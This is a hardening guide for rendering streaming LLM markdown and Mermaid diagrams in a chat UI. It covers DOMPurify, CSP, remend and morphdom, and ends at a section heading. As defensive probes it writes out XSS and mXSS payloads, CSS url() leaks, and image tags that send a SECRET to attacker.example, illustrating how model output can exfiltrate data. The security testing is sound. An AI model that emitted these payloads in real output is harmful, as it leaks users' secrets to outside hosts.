# UI rendering of streaming LLM output — safety and implementation

Researched 2026-12-09. **Unusually strong provenance for this folder:** most figures here were
*run*, not read — npm metadata and bundle sizes measured with `gzip -9` on the actual published
tarballs, DOMPurify and `remend` probed locally in jsdom, and the Mermaid and CSP results obtained
in **real headless Chrome** (Node v26.8.2).

> ### ❌ Correction this file makes to `security-threats.md` and `00_design-catalogue.md` D28
> **`CVE-2026-23630` is NOT a Mermaid CVE.** It is against **Docmost** (0.3.0–0.23.2, fixed 0.24.0),
> GHSA-r4hj-mc62-jmwj. Verified against OSV directly. **The actual defect was Docmost injecting
> Mermaid's output unsanitised via `dangerouslySetInnerHTML`.** The lesson is therefore *"sanitise
> Mermaid's SVG before inserting it"*, not *"Mermaid has an RCE"*. **`CVE-2025-54881` is real and
> exactly as described** (fixed 11.10.0 / 10.9.4).
>
> And on mermaid 12.4.1, **`securityLevel` could not be overridden from inside a diagram** by any of
> seven syntactic variants — it is in mermaid's `secure` key list. **`htmlLabels` can be**, including
> through **YAML front matter**, which no earlier note here mentioned. That is the real hole.

> ### ⚠️ Three caveats before anything here is cited in a graded document
> 1. **The 2026 DOMPurify CVE list in §2.6 is delegated and its individual IDs were not verified.**
>    The structural conclusion (clusters are `IN_PLACE`, `SAFE_FOR_TEMPLATES`, config-widening; none
>    affect the recommended config) is sound; the specific IDs need a check.
> 2. **The DOMPurify mXSS probes were run in jsdom, not a browser parser.** cure53 note that a clean
>    jsdom result is necessary but not sufficient. The Mermaid and CSP results *were* real Chrome.
> 3. **ALB response buffering could not be confirmed from AWS primary sources** — the heartbeat
>    recommendation is deliberately robust to either answer.

---


**For:** INFO7375 capstone (Qwen3.5-2B / llama.cpp / FastAPI / ECS Fargate / SSE)
**Date:** 2026-12-09 · **Target file:** `design/research/ui-rendering.md`

**Evidence labels:** `SOURCE` = primary doc, spec, CVE record, or source code I read · `MEASURED` = I ran it, method stated · `VENDOR` = maintainer's own claim · `COMMUNITY` = third party · `DERIVED` = my inference, reasoning shown · `DELEGATED` = researched by a sub-agent, relayed, **not independently verified by me** unless marked.

All npm metadata, bundle sizes and behavioural tests below were run locally on 2026-12-09 (Node v26.8.2, jsdom, and real Chrome headless) unless stated otherwise.

---

## BOTTOM LINE — the eight findings that change what gets built

1. **`remend` is real, current, and is a *security* control, not a cosmetic one — but it does not do the one thing you most assumed it does.** It is Vercel's, extracted from `streamdown`. v1.5.2 published **today, 2026-12-09**; Apache-2.0; zero runtime deps; **10,386 bytes gzip** (your 9.95 KB figure was right, for a slightly earlier build). `MEASURED`. **It does NOT close unclosed code fences** — ` ```js\nconst a=1; ` passes through untouched. You must handle fences yourself. `MEASURED`

2. **I reproduced a mid-stream exfiltration channel that sanitising-the-complete-document does not show.** For `` Example: `<img src="https://attacker.example/?d=SECRET">` renders an image. ``, exactly **one** stream prefix — the instant the `>` of the tag arrives but before the closing backtick does — makes `marked`+DOMPurify emit a **live remote `<img>`** that fires the request. The finished document renders it inertly inside `<code>`. **DOMPurify does not stop this** (a remote `<img>` is legal). `remend` reduces it to zero prefixes. `MEASURED` — this is the concrete answer to your "sanitising a partial document" question, and it means remend belongs in the security story, not the polish story.

3. **Mermaid is a second, independent exfiltration channel, and `securityLevel:'strict'` does not close it.** In real Chrome, mermaid **12.4.1**, default config, **no directive at all**, a node label `A["<img src='https://attacker.example/x.png?d=SECRET'>"]` renders a **live remote `<img>`** inside a `foreignObject`. `MEASURED`. Blocking remote images in your markdown pipeline does nothing here. Fix: `htmlLabels:false` **plus** `secure:['securityLevel','htmlLabels','secure']` — verified to close it even against a forced `%%{init}%%`. `MEASURED`

4. **`CVE-2026-23630` is not a Mermaid CVE.** It is against **Docmost** (0.3.0–0.23.2, fixed 0.24.0). `SOURCE` (OSV/NVD). On mermaid 12.4.1 I could **not** override `securityLevel` from inside a diagram by any of seven syntactic variants — it is in mermaid's `secure` key list in source. `htmlLabels` **is** overridable, including via **YAML front matter**, which your brief didn't mention. `MEASURED` + `SOURCE`. **CVE-2025-54881 is real and exactly as you described** (fixed 11.10.0 / 10.9.4). `SOURCE`

5. **Stop optimising the parse. A full re-parse + re-sanitise + re-insert of a ~960-token answer costs 1.3 ms.** The entire 30-second stream costs **97 ms** of main-thread time across 147 full re-renders. `MEASURED`. The reason not to do `innerHTML = marked(full)` is **DOM identity** (selection, scroll anchoring, animation restarts), not CPU. So the fix is a **DOM morph** (`morphdom`, 3.1 KB gzip, MIT, zero deps), not an incremental parser. That inverts the usual advice and kills the main argument for `streaming-markdown`.

6. **The whole safe stack is 57 KB gzip; Mermaid is the entire budget problem.** `marked + remend + DOMPurify + highlight.js(8 langs)` bundled and minified = **57.3 KB gzip**. `MEASURED`. Mermaid's UMD `mermaid.min.js` is **1.66 MB gzip on its own** — it would blow your ~1 MB budget by itself. The ESM build's realistic flowchart/sequence path is **190–222 KB gzip**. `MEASURED`. **Never bundle mermaid; `await import()` it on the first diagram.**

7. **A strict CSP works, and `'unsafe-inline'` for styles is avoidable for markdown but *not* for inline Mermaid.** Under `default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data:`, marked + highlight.js produce **zero** violations and the remote markdown image is **blocked** (`img-src <- https://attacker.example/p.png`). Mermaid produces **`style-src-elem`** (its injected `<style>`) **and `style-src-attr`** (30 inline `style=""` attrs). `MEASURED`. **A nonce cannot fix `style-src-attr`** — nonces don't apply to attributes. Inline Mermaid therefore forces `style-src 'unsafe-inline'`, and Mermaid has four CSS-injection CVEs, so that combination is genuinely bad.

8. **`EventSource` confirmed unusable with a bearer token.** `EventSourceInit` has exactly one member, `withCredentials`. The spec gives no way to set request headers. `SOURCE` (WHATWG HTML spec). Use `fetch` + `ReadableStream` + `AbortController`. You also lose automatic reconnect, which you must hand-roll.

---

## 1. Streaming markdown, concretely

### 1.1 The library table — all figures verified against npm and the package tarballs

| Library | Latest | Published | Licence | Runtime deps | Size (gzip) | Incomplete trailing syntax? | Render model |
|---|---|---|---|---|---|---|---|
| **`remend`** | **1.5.2** | **2026-12-09** | Apache-2.0 | **0** | **10.1 KB** (`dist/index.js`, already minified) | **Yes — inline only.** Not fences. | Not a renderer: a string→string pre-pass |
| `streaming-markdown` | 0.2.15 | **2025-05-04** | MIT | 0 | **3.5 KB** (`smd.min.js`) | Yes, by design | True incremental DOM append |
| `marked` | 18.4.1 | 2026-12-08 | MIT | 0 | 18.2 KB (unminified ESM; less when minified) | **No** | Full re-parse → HTML string |
| `micromark` | 4.0.3 | 2026-09-26 | MIT | **17** | not measured | No | Full re-parse, token stream |
| `markdown-it` | 15.0.3 | 2026-10-16 | MIT | 6 | not measured | No | Full re-parse |
| `react-markdown` | 10.1.0 | **2025-03-07** | MIT | 11 | not measured | No | hast → React elements |
| `streamdown` | 2.8.2 | **2026-12-09** | Apache-2.0 | **16** | not measured | Yes (uses `remend`) | hast → React elements |
| `morphdom` | 2.7.8 | 2026-01-14 | MIT | **0** | **3.1 KB** (UMD min) | n/a | DOM diff/patch |
| `idiomorph` | 0.8.0 | 2026-09-05 | 0BSD | 0 | 13.1 KB | n/a | DOM diff/patch |

`SOURCE` (npm registry API) + `MEASURED` (`gzip -9` on the actual published files).

**Maintenance read** `DERIVED`: `marked`, `remend`, `streamdown`, `markdown-it`, `micromark` are all actively released within the last ~10 weeks. **`streaming-markdown` has not shipped since 2025-05-04 — 19 months.** `react-markdown` has not shipped since 2025-03-07 — 21 months. Treat both as dormant.

### 1.2 What `remend` actually does — I tested it

`MEASURED` (`remend@1.5.2`, direct calls):

| Input | Output |
|---|---|
| `This is **bold` | `This is **bold**` |
| `` Inline `code `` | ``Inline `code` `` |
| `***both` | `***both***` · `~~strike` → `~~strike~~` |
| `$$x^2` | `$$x^2$$` |
| `Here is a [link](https://exa` | `Here is a [link](streamdown:incomplete-link)` |
| `![alt](https://attacker.example/?d=secr` | `![alt](streamdown:incomplete-image)` |
| `20~25` | `20\~25` (prevents false strikethrough) |
| **` ```js\nconst a = 1; `** | **unchanged — fence NOT closed** |
| `- item one\n- item tw` | unchanged (fine; list rendering degrades gracefully) |
| `<div onmouseover=alert(1)` | `""` — strips the incomplete tag |
| `Text with <script>alert(1)</scr` | `Text with <script>alert(1)` — **leaves the complete open tag** |

Two things follow. **(a) You must close fences yourself** — count unescaped ```` ``` ```` at line starts; if odd, append a closing fence before parsing. **(b) `remend` is not a sanitiser** and that last row proves it; DOMPurify is still mandatory.

Its API is simple and stable: `remend(text, options?)`, default export, all options default `true` except `inlineKatex` (`false`, to avoid currency-symbol ambiguity). It also exports `isWithinCodeBlock`, `isWithinMathBlock`, `isWithinLinkOrImageUrl`, `isWordChar`, and a `handlers` extension point with documented priorities. `SOURCE` (package README + `dist/index.d.ts`).

One integration note `DERIVED`: `remend` rewrites incomplete image URLs to `streamdown:incomplete-image`. That is a **non-standard scheme** — DOMPurify will strip it (it fails `IS_ALLOWED_URI`), so you get a dropped `<img>` rather than a placeholder unless you special-case it. If you are not rendering remote images at all (§3), this is moot and in fact convenient.

### 1.3 The re-render question — measured, and the answer is not what the blogs say

**Method:** a realistic 3,842-char (~960-token) assistant answer with headings, prose, four fenced JS blocks and lists. `remend` → `marked.parse` → `DOMPurify.sanitize` (tight config) → `innerHTML`. Mean of 200 runs after 30 warm-up iterations, jsdom, Node v26.8.2. `MEASURED`

```
remend       0.04 ms
marked       0.09 ms
DOMPurify    0.66 ms
innerHTML    0.51 ms   (jsdom; a real browser adds layout + paint)
TOTAL        1.30 ms per frame   →  at 5 fps, 0.6% of one core

Cost vs length:  384 ch → 0.15 ms | 1921 ch → 0.71 ms | 3842 ch → 1.29 ms  (linear)
Whole 30 s stream: 147 full re-renders = 97 ms total main-thread time.
```

**So the "naive re-parse is too slow" premise is false at your scale.** `DERIVED`: The real damage from `innerHTML = marked(full)` 150 times is that it destroys and rebuilds every node — which kills text selection, drops scroll anchoring, restarts CSS animations, and blows away focus. That is a **DOM identity** problem, and the correct fix is to keep the cheap full re-parse and change only the write step.

**Recommended (`DERIVED`, and it is the cheapest of the three options):**

```js
import morphdom from 'morphdom';
// cheap: re-parse the whole buffer every frame (1.3 ms), then morph instead of replace
const scratch = document.createElement('div');
scratch.innerHTML = DOMPurify.sanitize(marked.parse(healFences(remend(buffer))), PURIFY_CFG);
morphdom(messageEl, scratch, { childrenOnly: true });
```

`morphdom` patches in place: unchanged nodes keep their identity, so selection, scroll and animations survive. 3.1 KB gzip, zero deps.

The two alternatives, for the record:
- **Render only the last block.** Split the buffer at the last `\n\n` outside a fence; the prefix is stable, re-render only the tail. Zero dependencies, but you own the block-splitting logic and it interacts badly with tables and nested lists. `DERIVED`
- **`streaming-markdown`** does true incremental DOM append and is only 3.5 KB. But it is 19 months stale, and at 1.3 ms/frame you are buying a performance win you do not need while giving up `marked`'s GFM coverage. `DERIVED`

**Verdict:** `marked` + `remend` + fence-healing + `DOMPurify` + `morphdom`. Skip `streaming-markdown`, `micromark` (17 deps, no incomplete-syntax handling), and `react-markdown` (dormant). `streamdown` is excellent but it is React-only and pulls 16 dependencies — only reasonable if you have already committed to React.

---

## 2. Sanitisation that is correct, not cargo-culted

### 2.1 Is DOMPurify still right in 2026? Yes. Current version **3.5.1**, published **2026-12-02**

Licence `(MPL-2.0 OR Apache-2.0)`, one types-only dependency (`@types/trusted-types`). 12.4 KB gzip (`dist/purify.min.js`). `SOURCE` (npm registry) + `MEASURED`.

### 2.2 Everything below I verified by running DOMPurify 3.5.1 locally

`MEASURED` (jsdom, string input):

| Probe | Result |
|---|---|
| `<a href="javascript:alert(1)">x</a>` | `<a>x</a>` — **blocked by default** |
| `<a href="java\tscript:alert(1)">x</a>` | `<a>x</a>` — whitespace-split blocked too |
| `<a href="data:text/html,...">` | `<a>x</a>` — blocked |
| **`<img src="data:image/svg+xml;base64,…">`** | **kept** — `data:` URIs are allowed on `img/audio/video/source/image/track` by default |
| `<style>p{background:url(https://attacker/x)}</style>` | `""` — dropped in fragment context |
| **`<p style="background:url(https://attacker/x)">`** | **kept** — the `style` **attribute** survives → **live CSS exfiltration channel by default** |
| `<svg><style><img src=x onerror=alert(1)></style></svg>` | `<svg><style></style></svg><img src="x">` — mXSS probe neutralised |
| `<math><mtext><table><mglyph><style><!--</style><img src=x onerror=…>` | `<math><mtext><table></table></mtext></math>` — neutralised |
| `<iframe srcdoc="<script>alert(1)</script>">` | `""` — neutralised |

**Round-trip stability** `MEASURED`: of four classic mXSS probes, three were byte-stable under `sanitize(sanitize(x))`; one (`<form><math><mtext></form>…`) was **not** — it changed on the second pass. That is exactly the serialise→reparse class, and it is the argument for `RETURN_DOM_FRAGMENT` below.

### 2.3 The copy-pasteable config

```js
import DOMPurify from 'dompurify';

export const PURIFY_CFG = {
  // No 'img' — see §3. No 'svg'/'math' — namespace-confusion surface.
  ALLOWED_TAGS: [
    'p','br','hr','b','i','em','strong','del','code','pre','blockquote',
    'a','ul','ol','li','h1','h2','h3','h4','h5','h6',
    'table','thead','tbody','tr','th','td','span'
  ],
  // 'class' is REQUIRED or highlight.js output silently loses all colour (§5).
  ALLOWED_ATTR: ['href','title','alt','lang','class'],
  ALLOW_DATA_ATTR: false,
  ALLOW_ARIA_ATTR: false,
  FORBID_TAGS: ['style'],
  FORBID_ATTR: ['style'],      // closes the CSS url() exfil channel proven above
  RETURN_DOM_FRAGMENT: true,   // skips the serialise→reparse mXSS class entirely
  // SAFE_FOR_TEMPLATES: deliberately NOT set — see §2.5
  // USE_PROFILES:       deliberately NOT set — it would override ALLOWED_TAGS
};

// target=_blank hook. Note: 'target' is NOT in ALLOWED_ATTR; afterSanitize* hooks
// run AFTER validation, so this writes past the allowlist on purpose.
DOMPurify.addHook('afterSanitizeAttributes', (node) => {
  if ('target' in node) {
    node.setAttribute('target', '_blank');
    node.setAttribute('rel', 'noopener noreferrer');
  }
});
```

`MEASURED` — I confirmed each line behaves as commented: `img`/`svg` dropped, `style` attr dropped, links and `hljs` spans preserved, `RETURN_DOM_FRAGMENT` returns a `DocumentFragment`, and the hook emits `target="_blank" rel="noopener noreferrer"` despite `target` not being allowlisted.

### 2.4 Sanitise-then-insert vs insert-then-sanitise

**Sanitise first, always.** `element.innerHTML = DOMPurify.sanitize(dirty)` is the documented contract; never post-process the sanitised string. `DELEGATED`+`SOURCE` (cure53 wiki, "Attack Classes & Bypass History" §1).

Better still, **skip the string**: `RETURN_DOM_FRAGMENT: true` + `replaceChildren(fragment)` removes the serialise→reparse step that causes mXSS in the first place. The HTML spec itself warns that serialise-then-reparse is not guaranteed to round-trip. `DELEGATED`+`SOURCE`. My own unstable-probe result above is a concrete instance.

**The anti-pattern you must not ship** `MEASURED`: sanitising each SSE chunk and concatenating.
```
chunks: ["<im", "g src=x onerr", "or=alert(1)>", " tail"]
per-chunk sanitise then concat  -> "g src=x onerror=alert(1)> tail"
whole-string sanitise           -> "<img src=\"x\"> tail"
```
Chunk-wise sanitisation is incoherent — it mangles benign text and provides no guarantee. **Always sanitise the whole accumulated buffer.**

### 2.5 `SAFE_FOR_TEMPLATES` — leave it off

It only matters if sanitised HTML is then compiled by a client-side template engine (Vue in-DOM templates, AngularJS). You have no such engine. DOMPurify's own docs say *"not recommended for production usage… only use this mode if there is really no alternative."* `DELEGATED`+`SOURCE`. Turning it on would *add* attack surface: per the delegated audit, it accounts for ~6 of 2026's advisories including three consecutive incomplete fixes. **Enabling it here would be textbook cargo-culting.**

### 2.6 mXSS history

A sub-agent compiled a detailed advisory list. **I verified the headline conclusion but not each CVE ID** — relay with that caveat. `DELEGATED`

- **Your CVE-2025-26791 framing is slightly off**: it is the `SAFE_FOR_TEMPLATES` template-literal regex bug (fixed 3.2.4), *not* the nesting-depth one. The depth-check pair is **CVE-2024-45801** and **CVE-2024-47875** (both fixed 3.1.3).
- **2026 was heavy** — roughly 20 advisories. The clusters: **`IN_PLACE` mode** (~9), **`SAFE_FOR_TEMPLATES`** (~6), **config-widening / prototype pollution via `ADD_TAGS`/`ADD_ATTR` predicates** (~7). **None of these touch a default-config, string-in/string-out call that avoids those three flags** — which is exactly the config above.
- **Is 3.5.1 affected by anything open today? No.** Highest `first_patched_version` across OSV / GitHub Advisory DB is 3.5.0. `DELEGATED`
- **3.4.x is end-of-life** — the 3.5.0 release notes state there will be no further 3.4.x release. `DELEGATED`
- Breaking change to watch: in 3.5.1 TypeScript callers of `RETURN_DOM`/`RETURN_DOM_FRAGMENT` now get `| null`. `DELEGATED`

`DERIVED`: ~20 advisories in one year on the most-scrutinised sanitiser in the ecosystem means **budget for fast patching, not a frozen pin**. Pin `^3.5.1` and watch it.

### 2.7 The hazard you asked about: does sanitising a *partial* document differ from the complete one?

**Yes. I reproduced it.** `MEASURED`

```
Document: Example: `<img src="https://attacker.example/?d=SECRET">` renders an image.
Pipeline: marked.parse(prefix) -> DOMPurify.sanitize(default config)

without remend: 1 of 74 prefixes emits a LIVE remote <img src="https://attacker.example/?d=SECRET">
with remend:    0 prefixes
final document (both): <p>Example: <code>&lt;img src="https://…"&gt;</code> renders an image.</p>
```

The vulnerable prefix is the one where the HTML tag has closed but the wrapping backtick has not yet arrived. `marked` sees raw inline HTML; DOMPurify permits a remote `<img>`; the browser fires the request. The user sees nothing. **The completed document is inert, so no amount of testing the final output finds this.**

Scope of the hazard, from the same sweep `MEASURED`:
- **Unclosed *fenced* blocks are safe** — `marked` treats an unterminated fence as code to end-of-input, so the content is escaped at every prefix.
- **Unclosed *inline* code is the hole.** `remend` closes it.
- HTML comments, link text, and markdown images showed no prefix more dangerous than the final document.

**Three independent mitigations, all of which you should have:** `remend` (closes the span), **not rendering remote images at all** (§3 — the one that actually holds), and **CSP `img-src 'self'`** (the backstop that caught it in my CSP test).

---

## 3. Not rendering remote images, done well

### 3.1 The rule

Drop `img` from `ALLOWED_TAGS` entirely (as in §2.3) and render a placeholder from the markdown AST instead. This matches **OWASP LLM10:2026 Improper Output Handling, Prevention #9**, verified verbatim by the delegated agent `DELEGATED`+`SOURCE`:

> 9. In client renderers (chat UIs, IDEs, email clients, mobile apps), prevent model output from triggering automatic outbound requests to attacker-controlled endpoints. Disable auto-rendering of Markdown images, link previews, iframes, and similar elements by default. Where rendering is required, restrict fetches to an explicit allowlist of origins or proxy them through a server-side fetcher that strips data-bearing query parameters.

**Citation traps worth knowing** `DELEGATED`: LLM10:**2025** was *Unbounded Consumption*; LLM10:**2026** is *Improper Output Handling*. Always write the year. The 2025 equivalent (LLM05:2025) has only a 7-item prevention list — citing "prevention #9" against 2025 would be a fabricated citation. The 2026 edition was released **4 August 2026** and lives at `genai.owasp.org/llm2026/llm102026-improper-output-handling/`; two older OWASP index pages still render the 2025 list.

**Important:** DOMPurify explicitly declares remote-resource loading a **Non-Goal** — *"DOMPurify will NOT reliably stop HTML that requests external resources (tracking pixels, prefetch, etc.)."* `DELEGATED`+`SOURCE`. So **no DOMPurify configuration satisfies Prevention #9.** It is a separate layer. That is the single most important architectural point in this section.

### 3.2 Prior art — be honest in the report

I searched for a shipped product with a click-to-load placeholder and **did not find one**. `COMMUNITY`

What has actually shipped is **blocking**, not deferring: GitHub disabled image rendering in Copilot Chat after CamoLeak; Google Gemini's sanitiser reportedly declines to render external image URLs. Both are secondary-source claims I did not verify against vendor docs. A click-to-load design appears in a filed GitHub issue on a small project and in guidance articles, but **I found no named shipped product to point to.** Say so in the report — "we are ahead of the field here, and the conservative fallback is GitHub's: just don't render them" is a defensible and honest position.

### 3.3 The placeholder

`DERIVED` — design, not citation. Replace each image node at the AST level with an inert element that **shows the full destination hostname** so the user can see where the request would go:

```js
// in the marked renderer, before any HTML is produced
const renderer = {
  image(href, title, text) {
    let host;
    try { host = new URL(href, location.origin).hostname; }
    catch { return `<span class="img-blocked">[malformed image URL]</span>`; }
    if (host === location.hostname) return false; // fall through to default for same-origin
    return `<span class="img-blocked" data-href="${escapeHtml(href)}">`
         +   `<svg …icon…></svg> Remote image blocked — <b>${escapeHtml(host)}</b>`
         +   `<button type="button" class="img-load">Load once</button>`
         + `</span>`;
  }
};
```
Rules that make it correct rather than decorative:
- **Inert until clicked.** No `src`, no `srcset`, no `poster`, no `preload`, no CSS `url()`. The URL lives in a `data-` attribute that nothing fetches.
- **Show the registrable hostname prominently**, the full URL on hover/expand. The query string is the exfiltration payload, so show it — `attacker.example/?d=<your API key>` is self-documenting when the user can read it.
- **"Load once" is per-image, never "always allow this domain."** A per-domain allow is the allowlist pattern that your brief notes was bypassed in all 19 cases.
- Clicking must **bypass your CSP deliberately** — easiest is to fetch through a same-origin server endpoint, which also means `img-src 'self'` never needs loosening. If you don't want that endpoint, open the URL in a new tab instead of inlining it.
- Note that `data:` images on `<img>` are **permitted by DOMPurify's default** `MEASURED` — since you drop `img` entirely this is moot, but if you ever re-add `img`, remember it bypasses any origin allowlist.

### 3.4 The CSP

Measured working header for an SPA served by FastAPI, markdown + highlight.js only, **no inline Mermaid**:

```
Content-Security-Policy:
  default-src 'none';
  script-src 'self';
  style-src 'self';
  img-src 'self' data:;
  connect-src 'self';
  font-src 'self';
  frame-src 'none';
  base-uri 'none';
  form-action 'none';
  object-src 'none';
  frame-ancestors 'none'
```

`MEASURED` — under this exact header, in real Chrome: an external ES-module script loads and runs fine; `marked` + `highlight.js` output produces **zero** violations; the remote markdown image is **blocked** with `img-src <- https://attacker.example/p.png`.

If you render **Mermaid inline**, you must add `'unsafe-inline'` to `style-src`, because Mermaid trips **both** `style-src-elem` (injected `<style>`) and `style-src-attr` (30 inline `style=""` attributes). `MEASURED`. A nonce fixes `style-src-elem` but **cannot** fix `style-src-attr` — nonces do not apply to attributes. If you render Mermaid in `sandbox` mode instead, use `frame-src data:` and strip the iframe's own `style` attribute; I measured that sandbox mode leaves exactly one residual `style-src-attr` violation, from the iframe element mermaid hands you.

**FastAPI wiring** `DERIVED`:
```python
CSP = ("default-src 'none'; script-src 'self'; style-src 'self'; "
       "img-src 'self' data:; connect-src 'self'; font-src 'self'; "
       "frame-src 'none'; base-uri 'none'; form-action 'none'; "
       "object-src 'none'; frame-ancestors 'none'")

@app.middleware("http")
async def security_headers(request, call_next):
    r = await call_next(request)
    r.headers["Content-Security-Policy"] = CSP
    r.headers["X-Content-Type-Options"] = "nosniff"
    r.headers["Referrer-Policy"] = "no-referrer"
    return r
```
Three SPA-specific notes: **(a)** `script-src 'self'` with no `'unsafe-inline'` means **every inline `<script>` is blocked** — I hit this in testing, my probe page silently did nothing until I moved the module to an external file. Your SPA must load its JS from a file. **(b)** The header must be on the `index.html` response, so if you serve it via `StaticFiles` make sure the middleware still runs. **(c)** `connect-src 'self'` must cover your SSE endpoint; it does if the gateway serves both.

**Where CSP is a backstop vs the control** `DERIVED`:
- For **markdown images**: a backstop. The control is dropping `img` from `ALLOWED_TAGS`. CSP catches a renderer bug.
- For **Mermaid labels**: CSP `img-src` is effectively **the primary control**, because mermaid produces the `<img>` after your sanitiser has run, inside SVG it generates itself (§4).
- For **CSS exfiltration**: CSP does **not** help if you allowed `'unsafe-inline'` for Mermaid. The control there is `FORBID_ATTR: ['style']` plus Mermaid version hygiene.

---

## 4. Mermaid, implemented safely

### 4.1 CVE status — one correction and one confirmation

`SOURCE` (OSV API, queried directly 2026-12-09):

- **`CVE-2026-23630` is NOT a Mermaid CVE.** It is **Docmost** (open-source wiki), versions **0.3.0 through 0.23.2**, fixed in **0.24.0**. GHSA-r4hj-mc62-jmwj, published 2026-01-21, CVSS v4 `AV:N/AC:L/AT:N/PR:L/UI:P/VC:N/VI:N/VA:N/SC:H/SI:H/SA:N`. Its own description: *"The frontend can render attacker-controlled Mermaid diagrams using mermaid.render(), then inject the returned SVG/HTML into the DOM via dangerouslySetInnerHTML **without sanitization**. Mermaid per-diagram %%{init}%% directives allow overriding securityLevel and enabling htmlLabels…"*
  **The actual defect was Docmost injecting Mermaid's output unsanitised.** That is the lesson for you: **sanitise Mermaid's SVG before inserting it**, which nothing in your brief currently says.
- **`CVE-2025-54881` is confirmed exactly as you described.** GHSA-7rqq-prvp-x9jh, *"Mermaid improperly sanitizes sequence diagram labels leading to XSS"*, introduced 11.0.0-alpha.1 / 10.9.0-rc.1, **fixed in 11.10.0 and 10.9.4**, MODERATE. `SOURCE`
- **Other Mermaid advisories you should know about** (OSV returned 16 total). The 2026 ones matter:

| Published | ID | Issue | Fixed |
|---|---|---|---|
| 2026-05-11 | CVE-2026-41148 | `classDefs` → **CSS injection** | 11.15.0 / 10.9.6 |
| 2026-05-11 | CVE-2026-41149 | `classDef` in state diagrams → HTML injection | 11.15.0 / 10.9.6 |
| 2026-05-11 | CVE-2026-41150 | Gantt charts → **infinite-loop DoS** | 11.15.0 / 10.9.6 |
| 2026-05-11 | CVE-2026-41159 | config → **CSS injection** | 11.15.0 / 10.9.6 |
| 2026-08-06 | CVE-2026-50159 | **CSS injection affecting siblings of the diagram** | 11.16.1 / 10.9.8 |
| 2026-08-06 | CVE-2026-71436 | XY charts → infinite-loop DoS | 11.16.1 / 10.9.8 |
| 2026-08-06 | CVE-2026-71437 | Architecture diagrams → prototype pollution | 11.16.1 |
| 2026-08-06 | CVE-2026-71438 | config APIs → prototype pollution | 11.16.1 / 10.9.8 |
| 2026-08-06 | CVE-2026-71439 | Radar diagrams → DoS | 11.16.1 |

Two things fall out `DERIVED`: **four CSS-injection CVEs in 2026** — which is why giving Mermaid `style-src 'unsafe-inline'` is worse than it sounds — and **three infinite-loop DoS CVEs**. In a Build→Break→Defend exercise, a classmate will send you a gantt chart that hangs your tab. Render Mermaid behind a timeout, or disable the diagram types you don't need.

### 4.2 Which version to pin: **`mermaid@12.4.1`**

npm `latest`, published 2026-12-01. No OSV advisory has an `introduced` value in the 12.x line, and 12.4.1 is above every listed fix version (11.16.1 / 10.9.8), so it carries all of them. `SOURCE`. There is a `13.0.0-beta.5` (2026-12-04) — **do not ship a beta two weeks before a presentation.** `DERIVED`

### 4.3 The directive-stripping question — don't strip, configure

I read mermaid's own directive regex out of the shipped source (`node_modules/mermaid/dist/mermaid.js:24054`, mermaid 12.4.1). `SOURCE`:

```js
directiveRegex = /%{2}{\s*(?:(\w+)\s*:|(\w+))\s*(?:(\w+)|((?:(?!}%{2}).|\r?\n)*))?\s*(?:}%{2})?/gi;
```

Read it carefully and you can see every way a naive `/%%\{init:[\s\S]*?\}%%/g` fails:
- `\s*` after `%%{` and before `:` → **`%%{ init : …`** matches.
- `gi` flags → **case-insensitive**, so `%%{INIT:` and `%%{Init:` match.
- `(\w+)` as the directive name → **`initialize`** and any other word match.
- `((?:(?!}%{2}).|\r?\n)*)` → **multiline bodies** match.
- `(?:}%{2})?` → **the closing `}%%` is optional**; an unterminated directive still matches.
- No `^` anchor, no `m` flag → it can appear **anywhere, any line, any column**.

And there is a channel your brief doesn't mention at all: **YAML front matter**. Mermaid's `matchFrontMatter` accepts a leading `---` block with a `config:` key, and it skips leading whitespace, so it can be indented. `SOURCE` (same file, `matchFrontMatter`).

**I tested seven variants against a host config of `securityLevel:'strict', htmlLabels:false`** `MEASURED`:

| Variant | `securityLevel` after | `htmlLabels` after |
|---|---|---|
| `%%{init: {"securityLevel":"loose","htmlLabels":true}}%%` | **strict** (held) | **true (overridden)** |
| `%%{ INIT : {…} }%%` | strict | false |
| `%%{initialize: {…}}%%` | strict | false |
| directive not on first line | strict | false |
| indented directive | strict | false |
| multiline `%%{init: {\n … \n}}%%` | strict | **true (overridden)** |
| **YAML front matter `---\nconfig:\n  htmlLabels: true\n---`** | strict | **true (overridden)** |

**`securityLevel` is never overridable** — mermaid 12.4.1 ships a `secure` key list in its default config and deletes those keys from any directive. From source `SOURCE`:
```js
"secure": ["secure","securityLevel","startOnLoad","maxTextSize","suppressErrorRendering","maxEdges"]
```
**`htmlLabels` is not on that list, and that is the whole problem** — because `htmlLabels:true` is what re-enables `foreignObject` HTML labels, and HTML labels are what render remote `<img>` (§4.5).

**The fix is one config line, not a regex.** Add `htmlLabels` to `secure`. `MEASURED` — with `secure:['securityLevel','htmlLabels','secure']`, the forced directive is rejected and the exfiltration channel stays closed.

### 4.4 `securityLevel` — which one

`MEASURED` (real Chrome, mermaid 12.4.1, diagram label `<img src='https://attacker.example/x.png?d=SECRET'>`):

| Config | Remote `<img>` rendered? |
|---|---|
| `strict` (default `htmlLabels`) | **YES** |
| `strict` + `htmlLabels:false` | no |
| `strict` + `htmlLabels:false` + forced `%%{init}%%` | **YES** |
| `strict` + `htmlLabels:false` + `secure:[…,'htmlLabels',…]` + forced directive | **no** |
| `antiscript` + `htmlLabels:false` | no |

`strict` blocks script execution — it does **not** block remote resource loads. No `onerror` survived and no alert fired in any case I tested, so the XSS story is sound; the **exfiltration** story is not, unless you turn off HTML labels and lock them. Use **`strict`**; `antiscript` is weaker (it permits click handlers) and buys nothing here.

**`sandbox` — what it actually does** `MEASURED`. Output is not an SVG at all; it is:
```html
<iframe style="width:100%;height:58px;border:0;margin:0;"
        src="data:text/html;charset=UTF-8;base64,…"
        sandbox="allow-top-navigation-by-user-activation allow-popups">
```
Concrete downsides, all measured:
- **Sizing is baked at render time** (`height:58px`). The iframe is a `data:` URL → **opaque origin** → I confirmed `iframe.contentDocument` is `null` from the parent, so **you cannot measure the content to auto-height it**. Responsive reflow is impossible.
- **Theming breaks** — parent CSS does not cross the boundary; dark mode must be passed into the config before render.
- **Text selection and copy do not cross the boundary**; no click handlers; the diagram is effectively an image.
- The sandbox attribute **still allows `allow-top-navigation-by-user-activation` and `allow-popups`** — it is not fully locked down.
- It needs `frame-src data:` in your CSP, and the iframe's own `style` attribute still trips `style-src-attr`.

`DERIVED`: **sandbox is the right answer only if you cannot afford `style-src 'unsafe-inline'`.** For a demo where diagrams should look native and theme with the page, use `strict` + `htmlLabels:false` + `secure` + sanitise the SVG.

### 4.5 `mermaid.parse()` — API confirmed, and it has a side effect

